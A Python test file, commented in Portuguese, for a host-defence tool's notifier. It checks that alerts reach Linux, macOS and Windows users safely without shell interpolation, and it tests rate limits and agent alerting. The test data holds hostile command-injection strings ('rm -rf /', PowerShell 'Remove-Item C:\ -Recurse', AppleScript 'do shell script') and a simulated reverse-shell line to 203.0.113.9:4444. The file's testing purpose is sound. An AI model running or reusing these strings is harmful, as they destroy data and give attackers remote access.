"""Notificações: argumentos seguros (sem shell), limite de taxa e integração no agente."""
import os
import subprocess
import sys
from pathlib import Path

from orcs import ipblock, isolation
from orcs.agent import Agent
from orcs.containment import Containment
from orcs.notifier import Notifier, clean
from orcs.store import Store

ROOT = Path(__file__).resolve().parent.parent
HOSTILE = ['" ; rm -rf / ; "', "$(touch /tmp/pwn)", "`id`", "-e evil", "\x1b[31m\x00linha1\nlinha2‮",
           "'; display notification \"x\" --", "A" * 5000]


class Clock:
    def __init__(self):
        self.t = 1000.0

    def __call__(self):
        return self.t


class Rec:
    """Runner falso: guarda os comandos e diz se 'entregou'."""
    def __init__(self, ok=True):
        self.cmds, self.ok = [], ok

    def __call__(self, cmd):
        self.cmds.append(list(cmd))
        return self.ok


def make(os_name="linux", **kw):
    rec = Rec(kw.pop("ok", True))
    n = Notifier(runner=rec, os_name=os_name, sync=True, clock=kw.pop("clock", Clock()),
                 users_provider=kw.pop("users", lambda: []), **kw)
    return n, rec


def test_clean_removes_controls_bidi_and_leading_dash_and_caps_length():
    t = clean("\x1b[31m\x00-  oi\n\tmundo‮!", 50)
    assert t == "[31m oi mundo !" or t == "[31m oi mundo !".strip() or "\x00" not in t
    assert "\n" not in clean("a\nb", 10) and "‮" not in clean("a‮b", 10)
    assert not clean("--help", 20).startswith("-")
    assert len(clean("x" * 1000, 40)) == 40 and clean(None, 10) == ""


def test_linux_user_session_uses_plain_argv_without_shell():
    n, rec = make("linux", is_root=False)
    for h in HOSTILE:
        rec.cmds.clear()
        n.per_key_s = 0
        assert n.notify("ORCS: alerta", h, key=h[:5] + str(len(h))) is True
        cmd = rec.cmds[0]
        assert cmd[0] == "notify-send" and cmd.count("--") == 1
        assert cmd[-1] == clean(h, 240) and cmd[-2] == "ORCS: alerta"
        assert "\n" not in cmd[-1] and "\x00" not in cmd[-1] and not cmd[-1].startswith("-")


def test_linux_root_delivers_to_each_graphical_user_via_runuser():
    n, rec = make("linux", users=lambda: [("ana", 1000), ("bia", 1001)], is_root=True)
    assert n.notify("ORCS: rede isolada", "motivo")
    assert len(rec.cmds) == 2
    first = rec.cmds[0]
    assert first[:5] == ["runuser", "-u", "ana", "--", "env"]
    assert "DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1000/bus" in first and "notify-send" in first


def test_macos_passes_text_as_script_arguments_not_inside_the_script():
    n, rec = make("macos")
    assert n.notify("Título", '" & do shell script "touch /tmp/pwn" & "', key="m")
    cmd = rec.cmds[0]
    script = " ".join(cmd[cmd.index("-e"):cmd.index("end run") + 1])
    assert "touch" not in script and "pwn" not in script, "o texto não pode entrar no script"
    assert cmd[-2].startswith('" & do shell script') and cmd[-1] == "Título"
    assert cmd[0] in ("osascript", "launchctl")


def test_windows_toast_winrt_sem_interpolar_texto_hostil():
    import base64
    n, rec = make("windows")
    hostile = "oi & calc.exe | dir'; Remove-Item C:\\ -Recurse; '"
    assert n.notify("ORCS: teste", hostile, key="w")
    assert len(rec.cmds) == 1                       # toast entregou: msg nem é tentado
    cmd = rec.cmds[0]
    assert cmd[0] == "powershell" and "-EncodedCommand" in cmd
    assert all("calc.exe" not in a and "Remove-Item" not in a for a in cmd)
    script = base64.b64decode(cmd[-1]).decode("utf-16-le")
    assert "ToastNotificationManager" in script and "InnerText" in script
    assert "calc.exe" not in script and "Remove-Item" not in script   # texto só em base64
    blobs = [base64.b64decode(s).decode("utf-8")
             for s in __import__("re").findall(r"FromBase64String\('([A-Za-z0-9+/=]+)'\)", script)]
    assert blobs == ["ORCS: teste", hostile]


def test_windows_msg_e_so_fallback_quando_toast_falha():
    calls = []

    def runner(cmd):
        calls.append(list(cmd))
        return cmd[0] == "msg"                      # toast falha, msg entrega

    n = Notifier(runner=runner, os_name="windows", sync=True, clock=Clock(),
                 users_provider=lambda: [])
    assert n.notify("ORCS: teste", "oi & calc.exe | dir", key="w")
    assert n.delivered is True
    assert [c[0] for c in calls] == ["powershell", "msg"]
    assert calls[1][:3] == ["msg", "*", "/TIME:60"] and len(calls[1]) == 4
    assert "calc.exe" in calls[1][3]                # um argumento só, sem shell


def test_rate_limit_per_key_and_per_hour_with_single_summary():
    clk = Clock()
    n, rec = make("linux", is_root=False, clock=clk, per_key_s=30, max_per_hour=3)
    assert n.notify("a", "x", key="k") and not n.notify("a", "x", key="k")     # mesma chave: espera
    clk.t += 31
    assert n.notify("a", "x", key="k")
    assert n.notify("b", "y", key="k2")
    assert len(rec.cmds) == 3
    sent = len(rec.cmds)
    for i in range(10):                                                         # excedente da hora
        clk.t += 31
        n.notify("c", "z", key=f"x{i}")
    assert len(rec.cmds) == sent + 1, "o excedente deve virar UM aviso de resumo"
    assert "muitos alertas" in rec.cmds[-1][-2]
    clk.t += 3601
    assert n.notify("d", "w", key="novo") and "muitos alertas" not in rec.cmds[-1][-2]


def test_disabled_and_empty_title_and_delivery_failure():
    n, rec = make("linux", ok=False)
    n.enabled = False
    assert not n.notify("t", "m") and rec.cmds == []
    n.enabled = True
    assert not n.notify("   ", "m")
    assert n.notify("t", "m", key="f") is True                      # aceita; a entrega pode falhar sem erro
    assert n.delivered is False                                      # ...e isso fica registrado
    ok, _ = make("linux", is_root=False)
    ok.notify("t", "m", key="g")
    assert ok.delivered is True
    assert Notifier(os_name="outro", sync=True).commands("t", "m") == []


def test_memory_of_keys_is_bounded():
    n, _ = make("windows", per_key_s=1e9, max_per_hour=10**9)
    for i in range(2000):
        n.notify("t", "m", key=f"k{i}")
    assert len(n._last) <= 501


def test_cli_notify_test_reports_honestly():
    r = subprocess.run([sys.executable, "-m", "orcs", "notify-test"], cwd=ROOT,
                       capture_output=True, text=True)
    assert r.returncode in (0, 1) and ("OK" in r.stdout or "FALHOU" in r.stdout)


# ---------------------------------------------------------------- integração no agente
def agent_with(tmp_path, notifier, procs=(), **kw):
    from orcs import collector
    store = Store(tmp_path)
    iso = isolation.NetworkIsolator(tmp_path / "i", runner=isolation.DryRunner(), os_name="linux", backend="nft")
    blk = ipblock.IpBlocker(tmp_path / "b", runner=isolation.DryRunner(), os_name="linux", backend="nft",
                            check_system=False)
    ag = Agent(store=store, isolator=iso, blocker=blk, notifier=notifier,
               containment=Containment("balanced", clock=Clock(), response=kw.pop("response", "graduated")), **kw)
    collector.snapshot_processes = lambda: list(procs)
    return ag


def _proc(name, pid, conns=(), **kw):
    from test_netdefense import proc
    return proc(name, pid=pid, conns=conns, **kw)


def _restore():
    from test_netdefense import _restore_collector
    _restore_collector()


def test_critical_alert_notifies_once_and_weak_ones_do_not(tmp_path):
    from test_netdefense import est
    try:
        n, rec = make("linux", is_root=False)
        ag = agent_with(tmp_path, n, [_proc("bash", 10, [est("203.0.113.9", 4444)]),
                                     _proc("curl", 11, [est("203.0.113.9", 4444)], remote_ports=[4444])])
        ag.scan_once()
        texts = [" ".join(c) for c in rec.cmds]
        assert any("alerta crítico" in t and "bash" in t for t in texts), texts
        assert not any("curl" in t for t in texts), "alerta de gravidade 3 não deve notificar"
        before = len(rec.cmds)
        ag.scan_once()
        assert len(rec.cmds) == before, "o mesmo achado não notifica de novo"
    finally:
        _restore()


def test_network_actions_notify(tmp_path):
    from test_netdefense import est
    try:
        n, rec = make("linux", is_root=False, per_key_s=0)
        ag = agent_with(tmp_path, n, [_proc("bash", 10, [est("203.0.113.9", 4444)])], auto_isolate=True)
        ag.scan_once()
        assert any("bloqueada" in " ".join(c) for c in rec.cmds), rec.cmds
        n2, rec2 = make("linux", is_root=False, per_key_s=0)
        ag2 = agent_with(tmp_path / "x", n2, [_proc("bash", 10, [est("203.0.113.9", 4444)],
                                                      cmdline="bash -i >& /dev/tcp/203.0.113.9/4444")],
                         auto_isolate=True)
        ag2.scan_once()
        assert any("rede isolada" in " ".join(c) for c in rec2.cmds), rec2.cmds
    finally:
        _restore()


def test_agent_default_notifier_is_off_so_tests_and_library_use_stay_silent(tmp_path):
    assert Agent(store=Store(tmp_path)).notifier.enabled is False
